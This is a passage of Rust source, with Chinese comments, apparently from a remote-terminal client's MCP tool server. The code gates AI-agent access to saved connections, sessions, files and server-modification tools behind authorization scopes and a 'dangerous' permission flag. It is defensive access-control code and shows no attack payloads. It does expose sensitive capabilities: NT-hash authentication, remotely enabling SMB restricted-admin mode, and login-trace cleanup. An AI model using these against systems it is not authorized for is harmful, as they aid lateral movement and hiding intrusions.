    fields
}

/// 计算一次更新实际会保留/生效的危险配置项：除输入连接外，还包括因输入省略字段
/// 而被保留的原连接危险字段（例如未回填的 initCommands / 跳板机链 / 代理）。
fn effective_dangerous_fields(
    conn: &commands::NewConnection,
    original: Option<&jsh_core::ConnectionProfile>,
) -> Vec<&'static str> {
    let mut fields = connection_dangerous_fields(conn);
    if let Some(original) = original {
        let jump_preserved = conn.jump_hosts.is_empty()
            && !conn.clear_jump_hosts
            && !original.options.jump_hosts.is_empty();
        if jump_preserved && !fields.contains(&"jumpHosts") {
            fields.push("jumpHosts");
        }
    }
    fields
}

fn ensure_fields_not_dangerous(fields: &[&str], ctx: &CallContext, action: &str) -> Result<(), String> {
    if ctx.dangerous {
        return Ok(());
    }
    if !fields.is_empty() {
        return Err(format!(
            "{action}连接包含危险配置项（{}）：需要 --mcp-allow dangerous 授权（Write 授权不足以启用初始化命令/清理/受限管理员/SMB WMI/跳板机/代理等危险能力）",
            fields.join(", ")
        ));
    }
    Ok(())
}

fn ensure_connection_not_dangerous(
    conn: &commands::NewConnection,
    ctx: &CallContext,
    action: &str,
) -> Result<(), String> {
    let fields = effective_dangerous_fields(conn, None);
    ensure_fields_not_dangerous(&fields, ctx, action)
}

fn ensure_connection_not_dangerous_on_update(
    conn: &commands::NewConnection,
    original: &jsh_core::ConnectionProfile,
    ctx: &CallContext,
) -> Result<(), String> {
    let fields = effective_dangerous_fields(conn, Some(original));
    ensure_fields_not_dangerous(&fields, ctx, "更新")
}

fn ensure_profile_dangerous_allowed(
    profile: &jsh_core::ConnectionProfile,
    ctx: &CallContext,
    action: &str,
) -> Result<(), String> {
    if ctx.dangerous {
        return Ok(());
    }
    let fields = profile_dangerous_fields(profile);
    if !fields.is_empty() {
        return Err(format!(
            "连接 {}（{}:{}）包含危险配置项（{}），{action} 需要 --mcp-allow dangerous 授权",
            profile.name,
            profile.host,
            profile.port,
            fields.join(", ")
        ));
    }
    Ok(())
}

/// 校验跳板机 profileRef 引用的连接存在且在当前授权范围内（防止经引用跳板越权）；
/// 内联跳板机（无 profileRef，直接手填 host/port）同样必须命中主机授权范围。
fn check_jump_host_refs_scope(
    state: &AppState,
    conn: &commands::NewConnection,
    ctx: &CallContext,
) -> Result<(), String> {
    let store = state.store.as_ref();
    for (idx, jh) in conn.jump_hosts.iter().enumerate() {
        if let Some(raw) = jh
            .profile_ref
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
        {
            let Some(store) = store else {
                return Ok(());
            };
            let pid = raw
                .parse::<u64>()
                .map(jsh_core::ProfileId)
                .map_err(|_| format!("跳板机 #{} 引用的连接 id 无效: {raw}", idx + 1))?;
            if store.profile(pid).is_none() {
                return Err(format!("跳板机 #{} 引用的连接不存在: {raw}", idx + 1));
            }
            check_profile_scope(state, pid, ctx)?;
            continue;
        }
        if !has_scope_filter(ctx) {
            continue;
        }
        let host = jh.config.host.trim();
        let port = jh.config.port;
        let synthetic = jsh_core::ConnectionProfile::new("", Protocol::Ssh, host, port);
        if !profile_matches_scope(&synthetic, &ctx.allowed_tags, &ctx.allowed_hosts) {
            return Err(format!(
                "跳板机 #{} 的内联目标 {}:{} 不在当前 MCP 授权范围（{}）内：请改用授权主机，或引用授权范围内的已保存连接（profileRef）",
                idx + 1,
                host,
                port,
                format_scope_desc(ctx)
            ));
        }
    }
    Ok(())
}

/// 编辑连接时若跳板机链被保留（输入为空且未显式清除），同样按主机范围复核，
/// 防止原配置中的范围外内联跳板目标被继续沿用。
fn check_preserved_jump_hosts_scope(
    profile: &jsh_core::ConnectionProfile,
    ctx: &CallContext,
    action: &str,
) -> Result<(), String> {
    if !has_scope_filter(ctx) {
        return Ok(());
    }
    for (idx, jh) in profile.options.jump_hosts.iter().enumerate() {
        let synthetic =
            jsh_core::ConnectionProfile::new("", Protocol::Ssh, jh.host.trim(), jh.port);
        if !profile_matches_scope(&synthetic, &ctx.allowed_tags, &ctx.allowed_hosts) {
            return Err(format!(
                "{action}：保留的跳板机 #{}（{}:{}）不在当前 MCP 授权范围（{}）内",
                idx + 1,
                jh.host.trim(),
                jh.port,
                format_scope_desc(ctx)
            ));
        }
    }
    Ok(())
}

/// 与 commands::protocol_and_default_port 保持一致（仅用于授权范围预检）。
fn preview_protocol_and_default_port(kind: i32) -> (Protocol, u16) {
    match kind {
        1 => (Protocol::Rdp, 3389),
        2 => (Protocol::Vnc, 5900),
        3 => (Protocol::Telnet, 23),
        4 => (Protocol::Ftp, 21),
        5 => (Protocol::Smb, 445),
        6 | 7 => (Protocol::Local, 0),
        _ => (Protocol::Ssh, 22),
    }
}

/// 在调用 commands::*_impl 之前，按与 apply_conn_fields 相同的规则预演
/// 落库后的关键字段（host/port/group/tags），确保授权范围校验发生在任何
/// 凭证写入之前。
fn preview_profile_for_scope(
    base: Option<&jsh_core::ConnectionProfile>,
    conn: &commands::NewConnection,
) -> Result<jsh_core::ConnectionProfile, String> {
    let (proto, default_port) = preview_protocol_and_default_port(conn.kind);
    let port_num = conn.port.trim().parse::<u16>().unwrap_or(default_port);
    let mut p = base
        .cloned()
        .unwrap_or_else(|| jsh_core::ConnectionProfile::new("", Protocol::Local, "", 0));
    p.name = conn.name.trim().to_string();
    p.protocol = proto;
    p.host = conn.host.trim().to_string();
    p.port = port_num;
    if conn.kind == 6 {
        let serial_port = conn
            .serial
            .as_ref()
            .map(|s| s.port.trim())
            .filter(|s| !s.is_empty())
            .map(str::to_string)
            .unwrap_or_else(|| {
                if conn.host.trim().is_empty() {
                    conn.port.trim().to_string()
                } else {
                    conn.host.trim().to_string()
                }
            });
        p.host = serial_port;
        p.port = 0;
    }
    let group = match conn.group.as_deref() {
        Some(raw) => jsh_core::validate_group_name(raw)?,
        None => None,
    };
    jsh_core::set_group(&mut p, group.as_deref());
    Ok(p)
}

fn ensure_preview_in_scope(
    profile: &jsh_core::ConnectionProfile,
    ctx: &CallContext,
    action: &str,
) -> Result<(), String> {
    if profile_matches_scope(profile, &ctx.allowed_tags, &ctx.allowed_hosts) {
        return Ok(());
    }
    Err(format!(
        "{action}后的连接（{}:{}，分组 {:?}）不在当前 MCP 授权范围（{}）内",
        profile.host,
        profile.port,
        jsh_core::group_of(profile),
        format_scope_desc(ctx)
    ))
}

/// MCP 返回的连接 DTO 脱敏：移除 initCommands（可能内嵌敏感命令/令牌）。
fn sanitize_profile_for_mcp(mut value: Value) -> Value {
    if let Some(obj) = value.as_object_mut() {
        obj.remove("initCommands");
        obj.remove("init_commands");
    }
    value
}

/// 解析会话：显式 sid 必须存在；缺省回退当前活动会话；同时校验连接标签授权范围。
async fn resolve_sid(
    state: &AppState,
    args: &Value,
    ctx: &CallContext,
) -> Result<Option<SessionId>, String> {
    let resolved = if let Some(raw) = optional_sid(args)? {
        let sid = parse_sid(&raw)?;
        if state.ftp_sessions.contains_key(&sid) || state.smb_sessions.contains_key(&sid) {
            return Err(format!(
                "会话 {raw} 是文件会话（FTP/SMB），不支持终端读写；请改用文件工具"
            ));
        }
        if !state
            .runtime
            .sessions_snapshot()
            .iter()
            .any(|s| s.id == sid)
        {
            return Err(format!(
                "会话 {raw} 不存在或已关闭；用 list_sessions 查看当前会话"
            ));
        }
        Some(sid)
    } else {
        // 缺省只回退到 MCP 自己的会话，绝不占用/读写操作员当前窗口的活动会话。
        state.runtime.mcp_active_session_id()
    };
    if let Some(sid) = resolved {
        // 缺省回退到活动会话时同样拒绝把 FTP/SMB 文件会话当终端会话使用。
        if state.ftp_sessions.contains_key(&sid) || state.smb_sessions.contains_key(&sid) {
            return Err(format!(
                "会话 {} 是文件会话（FTP/SMB），不支持终端读写；请改用文件工具",
                sid.get()
            ));
        }
        check_session_scope(state, sid, ctx)?;
    }
    Ok(resolved)
}

async fn require_sid(
    state: &AppState,
    args: &Value,
    ctx: &CallContext,
) -> Result<SessionId, String> {
    resolve_sid(state, args, ctx)
        .await?
        .ok_or_else(|| {
            "当前没有 MCP 会话；请先调用 connect_profile（会返回独立 sid）或在参数中显式指定 sid"
                .to_string()
        })
}

fn sid_string(sid: SessionId) -> String {
    sid.get().to_string()
}

/// 不做换行截断，只截断超长输出；保留末尾（最有用的部分）并按字符边界切。
fn cap_output(s: &str, max: usize) -> (String, bool) {
    if s.len() <= max {
        return (s.to_string(), false);
    }
    let mut start = s.len() - max;
    while start < s.len() && !s.is_char_boundary(start) {
        start += 1;
    }
    (
        format!("…（已截断，仅保留末尾 {max} 字节）\n{}", &s[start..]),
        true,
    )
}

// ─── 工具分发 ───────────────────────────────────────────────────────────

pub async fn call(
    state: &AppState,
    tool: &str,
    args: &Value,
    ctx: &CallContext,
) -> Result<Value, String> {
    // 统一授权范围闸门：任何带显式 sid 的工具都先校验连接授权范围，
    // 防止某个 handler 忘记调用 check_session_scope（文件/转发/传输/服务端修改等）。
    if has_scope_filter(ctx) {
        match args.get("sid") {
            None | Some(Value::Null) => {}
            Some(Value::String(raw)) => {
                let trimmed = raw.trim();
                // `sid: "local"` 是文件工具强制本机的哨兵，不绑定会话；其余非空值必须是数字会话 id。
                if !trimmed.is_empty() && !trimmed.eq_ignore_ascii_case("local") {
                    check_session_scope(state, parse_sid(trimmed)?, ctx)?;
                }
            }
            Some(other) => {
                return Err(format!("sid 必须是字符串（例如 \"42\"），收到: {other}"));
            }
        }
    }
    match tool {
        // ── 连接管理 ──
        "list_profiles" => list_profiles(state, ctx),
        "get_profile" => get_profile(state, args, ctx),
        "create_profile" => create_profile(state, args, ctx),
        "update_profile" => update_profile(state, args, ctx),
        "delete_profile" => delete_profile(state, args, ctx),
        "connect_profile" => connect_profile(state, args, ctx).await,
        "reconnect_session" => reconnect_session(state, args, ctx).await,
        "close_session" => close_session(state, args, ctx).await,
        // ── 会话与终端 ──
        "list_sessions" => list_sessions(state, args, ctx),
        "read_terminal" => read_terminal(state, args, ctx).await,
        "send_input" => send_input(state, args, ctx).await,
        "run_command" => run_command(state, args, ctx).await,
        "resize_terminal" => resize_terminal(state, args, ctx),
        // ── 文件 ──
        "list_directory" => list_directory(state, args, ctx).await,
        "stat_path" => stat_path(state, args, ctx).await,
        "read_file" => read_file(state, args, ctx).await,
        "write_file" => write_file(state, args, ctx).await,
        "make_directory" => make_directory(state, args, ctx).await,
        "rename_path" => rename_path(state, args, ctx).await,
        "delete_path" => delete_path(state, args, ctx).await,
        "upload_file" => upload_file(state, args, ctx).await,
        "download_file" => download_file(state, args, ctx).await,
        "upload_compressed" => upload_compressed(state, args, ctx).await,
        "download_compressed" => download_compressed(state, args, ctx).await,
        // ── 端口转发 ──
        "list_forwards" => list_forwards(state, args),
        "add_forward" => add_forward(state, args),
        "remove_forward" => remove_forward(state, args),
        // ── 传输队列 ──
        "list_transfers" => {
            // 标签授权下只展示本授权范围内的会话任务；本地复制（session 0）不绑定会话。
            let tasks: Vec<_> = state
                .runtime
                .transfer_tasks()
                .into_iter()
                .filter(|r| {
                    r.session_id == 0
                        || check_session_scope(state, jsh_core::SessionId(r.session_id), ctx)
                            .is_ok()
                })
                .collect();
            Ok(json!(tasks))
        }
        "cancel_transfer" => cancel_transfer(state, args, ctx),
        // ── 设置 ──
        "get_settings" => Ok(safe_settings_json(&AppSettings::load(
            state.store.as_deref(),
        ))),
        "update_settings" => update_settings(state, args),
        // ── 服务端修改 ──
        "smb_restricted_admin_status" => smb_restricted_admin_status(state, args).await,
        "smb_enable_restricted_admin" => smb_enable_restricted_admin(state, args).await,
        "ssh_server_audit_status" => ssh_server_audit_status(state, args).await,
        "ssh_server_modify" => ssh_server_modify(state, args).await,
        "cleanup_session" => cleanup_session(state, args).await,
        other => Err(format!("未知工具: {other}")),
    }
}

// ─── 连接管理 ───────────────────────────────────────────────────────────

fn list_profiles(state: &AppState, ctx: &CallContext) -> Result<Value, String> {
    let Some(s) = &state.store else {
        return Ok(json!([]));
    };
    let items: Vec<Value> = s
        .profiles()
        .iter()
        .filter(|p| profile_matches_scope(p, &ctx.allowed_tags, &ctx.allowed_hosts))
        .map(|p| {
            sanitize_profile_for_mcp(
                serde_json::to_value(commands::profile_dto(s, p)).unwrap_or(Value::Null),
            )
        })
        .collect();
    Ok(json!(items))
}

fn get_profile(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let id = arg_str(args, "id")?;
    let pid = id
        .parse::<u64>()
        .map(jsh_core::ProfileId)
        .map_err(|_| format!("无效的连接 id: {id}"))?;
    let s = state
        .store
        .as_ref()
        .ok_or_else(|| "未启用持久化存储".to_string())?;
    let p = s
        .profile(pid)
        .ok_or_else(|| format!("连接不存在: {id}（用 list_profiles 查看）"))?;
    check_profile_scope(state, pid, ctx)?;
    Ok(sanitize_profile_for_mcp(
        serde_json::to_value(commands::profile_dto(s, &p)).map_err(|e| e.to_string())?,
    ))
}

fn protocol_kind_from_name(name: &str) -> Option<i32> {
    match name.trim().to_ascii_uppercase().as_str() {
        "SSH" => Some(0),
        "RDP" => Some(1),
        "VNC" => Some(2),
        "TELNET" => Some(3),
        "FTP" | "FTPS" => Some(4),
        "SMB" => Some(5),
        "SERIAL" => Some(6),
        "LOCAL" => Some(7),
        _ => None,
    }
}

fn auth_method_from_name(name: &str) -> Option<i32> {
    match name.trim().to_ascii_lowercase().as_str() {
        "" | "auto" | "unknown" => Some(0),
        "password" => Some(1),
        "publickey" | "public-key" | "key" | "nthash" | "nt-hash" => Some(2),
        "agent" => Some(3),
        _ => None,
    }
}

/// 从 `host:port` / `[::1]:22` 形式的 address 拆出 host 与 port（ProfileDto 回填用）。
fn split_address_host_port(address: &str) -> (String, String) {
    let a = address.trim();
    if let Some(rest) = a.strip_prefix('[') {
        if let Some(end) = rest.find(']') {
            let host = rest[..end].to_string();
            let after = &rest[end + 1..];
            let port = after.strip_prefix(':').unwrap_or("").to_string();
            return (host, port);
        }
    }
    if let Some((h, p)) = a.rsplit_once(':') {
        if !h.is_empty()
            && !p.is_empty()
            && !h.contains(':')
            && p.chars().all(|c| c.is_ascii_digit())
        {
            return (h.to_string(), p.to_string());
        }
    }
    (a.to_string(), String::new())
}

/// 给 NewConnection 补齐表单必填字段：MCP 调用方只需提供关心的字段。
///
/// 同时兼容把 `get_profile` / `list_profiles` 返回的 ProfileDto 直接回传给
/// `update_profile`：`protocol` → `kind`、`address` → `host` + `port`、
/// `authMethod` 字符串 → 数字、`privacy` → `privacyMode`、
/// `agentAllowedFingerprints` 数组 → 逗号分隔字符串；
/// DTO 中脱敏的 proxy 缺少 `password` 时补空串（语义：保留旧代理口令，不覆盖）。
fn normalize_connection(raw: Option<&Value>) -> Result<commands::NewConnection, String> {
    let mut v = raw
        .cloned()
        .ok_or_else(|| "缺少参数 connection（对象）".to_string())?;
    let obj = v
        .as_object_mut()
        .ok_or_else(|| "connection 必须是 JSON 对象".to_string())?;
    // ProfileDto 使用 protocol 字符串而非 kind：仅在 kind 缺失时映射。
    if !obj.contains_key("kind") {
        if let Some(proto) = obj.get("protocol").and_then(Value::as_str) {
            let kind = protocol_kind_from_name(proto)
                .ok_or_else(|| format!("未知协议: {}", proto.to_ascii_uppercase()))?;
            obj.insert("kind".into(), json!(kind));
        }
    }
    // kind 允许数字或协议名，方便 agent 直接写 "SSH" / "ssh"。
    if let Some(kind) = obj.get("kind").cloned() {
        if let Some(name) = kind.as_str() {
            let n = protocol_kind_from_name(name)
                .ok_or_else(|| format!("未知协议: {}", name.to_ascii_uppercase()))?;
            obj.insert("kind".into(), json!(n));
        }
    }
    // ProfileDto 只有 address（host:port）：host 缺失时解析回填。
    if !obj.contains_key("host") {
        if let Some(addr) = obj.get("address").and_then(Value::as_str) {
            let (host, port) = split_address_host_port(addr);
            obj.insert("host".into(), json!(host));
            if !obj.contains_key("port") && !port.is_empty() {
                obj.insert("port".into(), json!(port));
            }
        }
    }
    // ProfileDto 字段 privacy 对应 NewConnection 的 privacyMode。
    if !obj.contains_key("privacyMode") && obj.contains_key("privacy") {
        if let Some(privacy) = obj.remove("privacy") {
            obj.insert("privacyMode".into(), privacy);
        }
    }
    // ProfileDto authMethod 是描述字符串（password/publickey/agent/nthash/unknown）。
    if let Some(Value::String(method)) = obj.get("authMethod").cloned() {
        let n = auth_method_from_name(&method)
            .ok_or_else(|| format!("未知认证方式: {method}"))?;
        obj.insert("authMethod".into(), json!(n));
    }
    // ProfileDto agentAllowedFingerprints 是数组，NewConnection 需要逗号分隔字符串。
    if let Some(Value::Array(items)) = obj.get("agentAllowedFingerprints").cloned() {
        let joined = items
            .iter()
            .filter_map(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .collect::<Vec<_>>()
            .join(",");
        obj.insert("agentAllowedFingerprints".into(), json!(joined));
    }
    // ProfileDto rdpResolution 为 Option（可能 null），NewConnection 默认空串。
    if obj.get("rdpResolution").is_some_and(Value::is_null) {
        obj.remove("rdpResolution");
    }
    // ProxyInput 字段必须齐全：DTO 代理摘要不含 password，port 为数字。
    if let Some(Value::Object(px)) = obj.get_mut("proxy") {
        if let Some(Value::Number(n)) = px.get("port").cloned() {
            px.insert("port".into(), json!(n.to_string()));
        }
        if !px.contains_key("kind") || px.get("kind").is_some_and(Value::is_null) {
            px.insert("kind".into(), json!("socks5"));
        }
        for key in ["host", "port", "username", "password"] {
            if !px.contains_key(key) || px.get(key).is_some_and(Value::is_null) {
                px.insert(key.into(), json!(""));
            }
        }
    }
    for (key, default) in [
        ("name", json!("")),
        ("kind", json!(0)),
        ("host", json!("")),
        ("port", json!("")),
        ("username", json!("")),
        ("password", json!("")),
        ("domain", json!("")),
        ("vncUsernameAuth", json!(false)),
        ("authMethod", json!(0)),
        ("agentAllowedFingerprints", json!("")),
    ] {
        obj.entry(key).or_insert(default);
    }
    serde_json::from_value(v).map_err(|e| format!("connection 参数不合法: {e}"))
}

fn has_any_key(obj: &serde_json::Map<String, Value>, keys: &[&str]) -> bool {
    keys.iter().any(|k| obj.contains_key(*k))
}

/// update_profile 的回传合并：客户端用脱敏 DTO 读-改-写时，输入里省略的隐藏/危险
/// 字段（initCommands、清理/受限管理员/SMB WMI 开关、代理）沿用原值，避免被
/// `apply_conn_fields` 的默认值清空；显式提供（包括 false/[]/null）则按输入生效。
fn merge_preserved_connection_fields(
    raw: Option<&Value>,
    original: &jsh_core::ConnectionProfile,
) -> Result<Value, String> {
    let mut v = raw
        .cloned()
        .ok_or_else(|| "缺少参数 connection（对象）".to_string())?;
    let obj = v
        .as_object_mut()
        .ok_or_else(|| "connection 必须是 JSON 对象".to_string())?;
    if !has_any_key(obj, &["initCommands", "init_commands"])
        && !original.options.init_commands.is_empty()
    {
        obj.insert(
            "initCommands".into(),
            json!(original.options.init_commands.clone()),
        );
    }
    if !has_any_key(obj, &["loginCleanup", "login_cleanup"]) {
        obj.insert(
            "loginCleanup".into(),
            json!(original.options.login_cleanup),
        );
    }
    if !has_any_key(
        obj,
        &["autoEnableRestrictedAdmin", "auto_enable_restricted_admin"],
    ) {
        obj.insert(
            "autoEnableRestrictedAdmin".into(),
            json!(jsh_core::wants_restricted_admin_auto_enable(original)),
        );
    }
    if !has_any_key(obj, &["smbWmi", "smb_wmi"]) {
        obj.insert(
            "smbWmi".into(),
            json!(
                original
                    .options
                    .extra
                    .get("smb_wmi")
                    .is_some_and(|v| v == "true")
            ),
        );
    }
    if !obj.contains_key("proxy") {
        if let Some(px) = &original.options.proxy {
            obj.insert(
                "proxy".into(),
                json!({
                    "kind": match px.kind {
                        jsh_core::ProxyKind::Http => "http",
                        jsh_core::ProxyKind::Socks5 => "socks5",
                    },
                    "host": px.host,
                    "port": px.port.to_string(),
                    "username": px.username.clone().unwrap_or_default(),
                    // 空密码表示沿用旧口令引用（apply_conn_fields 语义）。
                    "password": "",
                }),
            );
        }
    }
    Ok(v)
}

fn create_profile(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let conn = normalize_connection(args.get("connection"))?;
    ensure_connection_not_dangerous(&conn, ctx, "新建")?;
    check_jump_host_refs_scope(state, &conn, ctx)?;
    let preview = preview_profile_for_scope(None, &conn)?;
    ensure_preview_in_scope(&preview, ctx, "新建")?;
    let dto = commands::create_profile_impl(state, conn)?;
    // 防御性复核：实际落库结果仍须在授权范围内；否则删除刚创建的连接与凭证。
    if let (Some(store), Ok(pid)) = (
        state.store.as_ref(),
        dto.id.parse::<u64>().map(jsh_core::ProfileId),
    ) {
        if let Some(saved) = store.profile(pid) {
            if !profile_matches_scope(&saved, &ctx.allowed_tags, &ctx.allowed_hosts) {
                let _ = commands::delete_profile_impl(state, &dto.id);
                return Err(format!(
                    "新建连接不在当前 MCP 授权范围（{}）内，已回滚",
                    format_scope_desc(ctx)
                ));
            }
        }
    }
    Ok(sanitize_profile_for_mcp(
        serde_json::to_value(dto).map_err(|e| e.to_string())?,
    ))
}

fn update_profile(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let id = arg_str(args, "id")?;
    let pid = id
        .parse::<u64>()
        .map(jsh_core::ProfileId)
        .map_err(|_| format!("无效的连接 id: {id}"))?;
    check_profile_scope(state, pid, ctx)?;
    let store = state
        .store
        .as_ref()
        .ok_or_else(|| "未启用持久化存储".to_string())?;
    let original = store
        .profile(pid)
        .ok_or_else(|| format!("连接不存在: {id}"))?;
    let merged = merge_preserved_connection_fields(args.get("connection"), &original)?;
    let conn = normalize_connection(Some(&merged))?;
    ensure_connection_not_dangerous_on_update(&conn, &original, ctx)?;
    check_jump_host_refs_scope(state, &conn, ctx)?;
    if conn.jump_hosts.is_empty() && !conn.clear_jump_hosts {
        check_preserved_jump_hosts_scope(&original, ctx, "更新")?;
    }
    // 旧连接在范围内不代表新值仍合法：必须按落库后的 host/port/group 再次校验范围，
    // 且预检在凭证写入之前完成，拒绝时不会覆盖原凭证。
    let preview = preview_profile_for_scope(Some(&original), &conn)?;
    ensure_preview_in_scope(&preview, ctx, "更新")?;
    let dto = commands::update_profile_impl(state, &id, conn)?;
    if let Some(store) = state.store.as_ref() {
        if let Some(saved) = store.profile(pid) {
            if !profile_matches_scope(&saved, &ctx.allowed_tags, &ctx.allowed_hosts) {
                let _ = store.upsert_profile(&original);
                return Err(format!(
                    "更新后的连接不在当前 MCP 授权范围（{}）内，已回滚连接配置",
                    format_scope_desc(ctx)
                ));
            }
        }
    }
    Ok(sanitize_profile_for_mcp(
        serde_json::to_value(dto).map_err(|e| e.to_string())?,
    ))
}

fn delete_profile(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let id = arg_str(args, "id")?;
    if let Ok(pid) = id.parse::<u64>().map(jsh_core::ProfileId) {
        check_profile_scope(state, pid, ctx)?;
    }
    commands::delete_profile_impl(state, &id)?;
    Ok(json!({ "id": id, "deleted": true }))
}

async fn connect_profile(
    state: &AppState,
    args: &Value,
    ctx: &CallContext,
) -> Result<Value, String> {
    let id = arg_str(args, "id")?;
    let pid = id
        .parse::<u64>()
        .map(jsh_core::ProfileId)
        .map_err(|_| format!("无效的连接 id: {id}"))?;
    check_profile_scope(state, pid, ctx)?;
    let profile = state
        .store
        .as_ref()
        .and_then(|s| s.profile(pid))
        .ok_or_else(|| format!("连接不存在: {id}"))?;
    ensure_profile_dangerous_allowed(&profile, ctx, "connect_profile")?;
    let sid = commands::connect_mcp_impl(state, &id).await?;
    Ok(json!({
        "id": id,
        "sid": sid,
        "headless": true,
        "isolated": true,
        "message": "已创建 MCP 独立无头会话（不会显示在操作员窗口，也不会改变操作员的活动会话）。后续 read_terminal/send_input/run_command 等请显式传入该 sid；省略 sid 时只使用 MCP 自己的会话。"
    }))
}

async fn reconnect_session(
    state: &AppState,
    args: &Value,
    ctx: &CallContext,
) -> Result<Value, String> {
    let raw = arg_str(args, "sid")?;
    let sid = parse_sid(raw.trim())?;
    let explicit_profile_raw = opt_str(args, "profileId")
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty());
    let explicit_tab_raw = opt_str(args, "tabId")
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty());
    let session = state
        .runtime
        .sessions_snapshot()
        .into_iter()
        .find(|s| s.id == sid);
    let had_session = session.is_some();
    let session_is_headless = session
        .as_ref()
        .is_some_and(|s| state.runtime.is_headless_session(s.id));
    // 旧会话仍存在时校验其连接范围；缺失时改由显式 profileId 的范围校验兜底。
    if session.is_some() {
        check_session_scope(state, sid, ctx)?;
    }
    // 显式 profileId/tabId 可在旧会话已不存在时重连：必须在调用实现前校验
    // 连接存在性、授权范围与数字格式，避免借显式 profileId 重连到范围外连接。
    let explicit_profile = if let Some(raw_pid) = explicit_profile_raw.as_deref() {
        let pid = raw_pid
            .parse::<u64>()
            .map(jsh_core::ProfileId)
            .map_err(|_| format!("无效的连接 id: {raw_pid}"))?;
        let profile = state
            .store
            .as_ref()
            .and_then(|s| s.profile(pid))
            .ok_or_else(|| format!("连接不存在: {raw_pid}"))?;
        check_profile_scope(state, pid, ctx)?;
        Some((pid, profile))
    } else {
        None
    };
    let explicit_tab_parsed = if let Some(raw_tab) = explicit_tab_raw.as_deref() {
        Some(
            raw_tab
                .parse::<u64>()
                .map(jsh_core::TabId)
                .map_err(|_| format!("无效标签 id: {raw_tab}"))?,
        )
    } else {
        None
    };
    let (profile_id, tab_id, target_profile) = match session {
        Some(session) => {
            // 旧会话存在时 runtime 以会话自身 profile/tab 重连；危险能力按实际目标校验。
            let profile = state
                .store
                .as_ref()
                .and_then(|s| s.profile(session.profile_id))
                .ok_or_else(|| format!("连接不存在: {}", session.profile_id.get()))?;
            (
                session.profile_id.get().to_string(),
                explicit_tab_raw.unwrap_or_else(|| session.tab_id.get().to_string()),
                profile,
            )
        }
        None => {
            let Some((pid, profile)) = explicit_profile else {
                return Err(format!(
                    "会话 {raw} 不存在；需同时提供 profileId 与 tabId 才能重连（用 list_sessions 查看当前会话）"
                ));
            };
            let Some(tab_id) = explicit_tab_raw else {
                return Err(format!(
                    "会话 {raw} 不存在；需同时提供 profileId 与 tabId 才能重连（缺少 tabId）"
                ));
            };
            (pid.get().to_string(), tab_id, profile)
        }
    };
    ensure_profile_dangerous_allowed(&target_profile, ctx, "reconnect_session")?;
    if had_session && !session_is_headless {
        return Err(format!(
            "会话 {raw} 属于操作员窗口（非 MCP 独立会话）；MCP 只能重连自己创建的独立会话，请使用 connect_profile 新建独立会话"
        ));
    }
    if !had_session {
        if let Some(tab) = explicit_tab_parsed {
            // 旧会话已不存在时由 MCP 发起重连：重建会话也必须是 headless，不能弹出 GUI 标签。
            state.runtime.mark_headless_tab(tab);
        }
    }
    let sid = commands::reconnect_session_impl(state, &raw, &profile_id, &tab_id).await?;
    if let Ok(parsed) = sid.parse::<u64>() {
        state
            .runtime
            .set_mcp_active_session(Some(jsh_core::SessionId(parsed)));
    }
    Ok(json!({ "sid": sid, "headless": true, "isolated": true, "message": "重连完成（MCP 独立会话）" }))
}

async fn close_session(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    let sid = arg_str(args, "sid")?;
    let parsed = parse_sid(&sid)?;
    check_session_scope(state, parsed, ctx)?;
    if let Some(profile) = profile_of(state, parsed) {
        ensure_profile_dangerous_allowed(&profile, ctx, "close_session")?;
    }
    commands::close_session_impl(state, &sid).await?;
    Ok(json!({ "sid": sid, "message": "关闭命令已发送" }))
}

// ─── 会话与终端 ─────────────────────────────────────────────────────────

fn list_sessions(state: &AppState, args: &Value, ctx: &CallContext) -> Result<Value, String> {
    // 默认只列出 MCP 自己的无头会话，避免模型误把操作员窗口里的会话当作 MCP 目标。
    let include_gui = args
        .get("includeGui")
        .and_then(Value::as_bool)
        .unwrap_or(false);
    let mcp_active = state.runtime.mcp_active_session_id();
    let gui_active = *state
        .active_sid
        .lock()
        .unwrap_or_else(|e| e.into_inner());
    let snapshot = state.runtime.sessions_snapshot();
    let mut listed: std::collections::HashSet<SessionId> = std::collections::HashSet::new();
    let mut items: Vec<Value> = Vec::new();
    for s in &snapshot {
        let headless = state.runtime.is_headless_session(s.id);
        if !headless && !include_gui {
            continue;
        }
        if check_session_scope(state, s.id, ctx).is_err() {
            continue;
        }
        listed.insert(s.id);
        let profile = state.store.as_ref().and_then(|st| st.profile(s.profile_id));
        items.push(json!({
            "id": s.id.get().to_string(),
            "profileId": s.profile_id.get().to_string(),
            "tabId": s.tab_id.get().to_string(),
            "name": session_name(state, s.id),
            "protocol": profile.as_ref().map(|p| commands::proto_name(p.protocol)).unwrap_or(""),
            "state": format!("{:?}", s.state),
            "headless": headless,
            "owner": if headless { "mcp" } else { "gui" },
            "active": mcp_active == Some(s.id),
            "guiActive": gui_active == Some(s.id),
        }));
    }
    // FTP/SMB 句柄在独立会话表中；若已在 SessionManager 快照中则不重复列出，
    // 未登记进快照的条目同样按 profile scope 过滤（不能因有过滤条件就全部隐藏）。
    let mut extra: Vec<(SessionId, &'static str, &'static str)> = Vec::new();
    for sid in state.ftp_sessions.iter().map(|e| *e.key()) {
        extra.push((sid, "FTP", "FTP 会话"));
    }
    for sid in state.smb_sessions.iter().map(|e| *e.key()) {
        extra.push((sid, "SMB", "SMB 会话"));
    }
    for (sid, proto, fallback_name) in extra {
        if listed.contains(&sid) {
            continue;
        }
        let headless = state.runtime.is_headless_session(sid);
        if !headless && !include_gui {
            continue;
        }
        if check_session_scope(state, sid, ctx).is_err() {
            continue;
        }
        let profile = profile_of(state, sid);
        let name = profile
            .as_ref()
            .map(|p| p.name.clone())
            .filter(|n| !n.trim().is_empty())
            .unwrap_or_else(|| fallback_name.to_string());
        let mut item = json!({
            "id": sid.get().to_string(),
            "name": name,
            "protocol": proto,
            "state": "Active",
            "headless": headless,
            "owner": if headless { "mcp" } else { "gui" },
            "active": mcp_active == Some(sid),
            "guiActive": gui_active == Some(sid),
        });
        if let Some(pid) = session_profile_id(state, sid) {
